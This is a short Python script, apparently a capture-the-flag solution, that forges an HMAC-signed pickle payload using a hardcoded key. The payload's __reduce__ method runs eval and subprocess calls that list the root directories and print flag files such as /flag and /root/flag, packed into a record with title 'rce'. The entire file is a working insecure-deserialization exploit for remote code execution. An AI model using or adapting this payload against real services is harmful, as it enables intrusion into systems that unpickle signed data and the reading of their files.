import pickle, base64, hmac, hashlib, sys
KEY=b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"
cmd="import os,subprocess;print('---FILES---');print(os.listdir('/'));print('---FLAG---');print(open('/flag').read() if os.path.exists('/flag') else 'noflag');print(open('/root/flag').read() if os.path.exists('/root/flag') else 'norootflag');print(open('/flag.txt').read() if os.path.exists('/flag.txt') else 'notxt')"
class E:
    def __reduce__(self):
        return (eval, ("{'title':'rce','body':__import__('subprocess').run(['python3','-c',%r],capture_output=True,text=True).stdout+__import__('subprocess').run(['sh','-c','ls -la / /root 2>/dev/null; cat /flag* /root/flag* 2>/dev/null'],capture_output=True,text=True).stdout,'tags':''}" % cmd,))
raw=pickle.dumps(E())
sig=hmac.new(KEY,raw,hashlib.sha256).hexdigest()
open(sys.argv[1],'wb').write((sig+"."+base64.b64encode(raw).decode()).encode())
print("ok",len(raw))
